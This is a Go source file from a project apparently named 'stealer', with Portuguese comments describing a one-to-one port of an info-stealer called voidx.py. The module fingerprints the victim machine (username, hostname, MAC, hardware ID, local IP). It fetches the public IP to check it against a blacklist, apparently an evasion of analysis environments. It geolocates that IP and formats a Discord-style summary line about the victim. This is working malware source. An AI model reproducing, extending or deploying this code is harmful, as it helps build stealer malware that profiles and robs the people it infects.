package system

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"runtime"
	"strings"
	"time"

	"stealer/internal/types"
)

// Gather coleta os campos síncronos (equivalentes ao início do voidx.py):
// username (getpass.getuser → %USERNAME%), hostname (socket.gethostname),
// MAC (uuid.getnode → primeira iface up não-loopback), HWID (wmic csproduct
// get uuid, 2ª linha) e OS. IP público/geo NÃO entram aqui.
func Gather(ctx context.Context) (types.SystemInfo, error) {
	var info types.SystemInfo
	info.OS = runtime.GOOS
	info.Username = os.Getenv("USERNAME")
	if h, err := os.Hostname(); err == nil {
		info.Hostname = h
	}
	info.MAC = localMAC()
	info.HWID = hwid(ctx)
	info.LocalIP = localIP() // LocalIP não existe no voidx.py; adição para debug.
	// error por simetria: Gather nunca falha (sempre retorna nil).
	return info, nil
}

// MACUUID converte o MAC (formato colonizado) para o equivalente de
// str(uuid.UUID(int=mac)) usado em CheckMAC: os 6 bytes do MAC ocupam os
// últimos 6 bytes de um UUID de 128 bits, com zero-padding à esquerda.
// BUG herdado: CheckMAC compara este UUID formatado (8-4-4-4-12) contra
// blacklistMAC (MACs colonizados) — nunca casa. O check de MAC é dead code em
// ambos os lados; mantido 1:1 com o voidx.py.
func MACUUID(mac string) UUID {
	var u UUID
	hw, err := net.ParseMAC(mac)
	if err != nil || len(hw) < 6 {
		return u
	}
	copy(u[10:16], hw[len(hw)-6:])
	return u
}

// FetchPublicIP replica g3t1p(): GET https://api.ipify.org com timeout curto.
func FetchPublicIP(ctx context.Context) (string, error) {
	ctx, cancel := context.WithTimeout(ctx, 5*time.Second)
	defer cancel()

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, "https://api.ipify.org", nil)
	if err != nil {
		return "", err
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(io.LimitReader(resp.Body, 16<<10))
	if err != nil {
		return "", err
	}
	return strings.TrimSpace(string(body)), nil
}

// FetchIPForBlacklist replica `curl ifconfig.me` do voidx.py L65, usado só no
// pre-check síncrono de blacklist (o curl sem path segue o 301 para /ip).
func FetchIPForBlacklist(ctx context.Context) (string, error) {
	ctx, cancel := context.WithTimeout(ctx, 5*time.Second)
	defer cancel()

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://ifconfig.me/ip", nil)
	if err != nil {
		return "", err
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(io.LimitReader(resp.Body, 64))
	if err != nil {
		return "", err
	}
	return strings.TrimSpace(string(body)), nil
}

// FetchGeo replica o lookup em geolocation-db do globalInfo():
// GET https://geolocation-db.com/jsonp/{ip} → JSONP "callback({...})",
// do qual o Python remove "callback(" e o "})" final antes do json.loads.
func FetchGeo(ctx context.Context, ip string) (country, code, state string, err error) {
	ctx, cancel := context.WithTimeout(ctx, 5*time.Second)
	defer cancel()

	url := fmt.Sprintf("https://geolocation-db.com/jsonp/%s", ip)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return "", "", "", err
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", "", "", err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(io.LimitReader(resp.Body, 16<<10))
	if err != nil {
		return "", "", "", err
	}
	text := string(body)
	text = strings.Replace(text, "callback(", "", 1)
	text = strings.Replace(text, "})", "}", 1)

	var data struct {
		CountryName string `json:"country_name"`
		CountryCode string `json:"country_code"`
		State       string `json:"state"`
	}
	if err := json.Unmarshal([]byte(text), &data); err != nil {
		return "", "", "", err
	}
	return data.CountryName, strings.ToLower(data.CountryCode), data.State, nil
}

// GlobalInfo replica globalInfo(): ":flag_xx:  - `USER | IP (Country)`".
func GlobalInfo(info types.SystemInfo) string {
	return fmt.Sprintf(":flag_%s:  - `%s | %s (%s)`",
		info.CountryCode, strings.ToUpper(info.Username), info.PublicIP, info.Country)
}

// localMAC replica uuid.getnode(): primeira interface up, não-loopback.
func localMAC() string {
	ifaces, err := net.Interfaces()
	if err != nil {
		return ""
	}
	for _, iface := range ifaces {
		if iface.Flags&net.FlagUp == 0 || iface.Flags&net.FlagLoopback != 0 {
			continue
		}
		if len(iface.HardwareAddr) < 6 {
			continue
		}
		allZero := true
		for _, b := range iface.HardwareAddr {
			if b != 0 {
				allZero = false
				break
			}
		}
		if allZero {
			continue
		}
		return iface.HardwareAddr.String()
	}
	return ""
}

// localIP retorna o primeiro IPv4 não-loopback disponível.
func localIP() string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return ""
	}
	for _, addr := range addrs {
		ipnet, ok := addr.(*net.IPNet)
		if !ok || ipnet.IP.IsLoopback() {
			continue
		}
		if v4 := ipnet.IP.To4(); v4 != nil {
			return v4.String()
		}
	}
	return ""
}
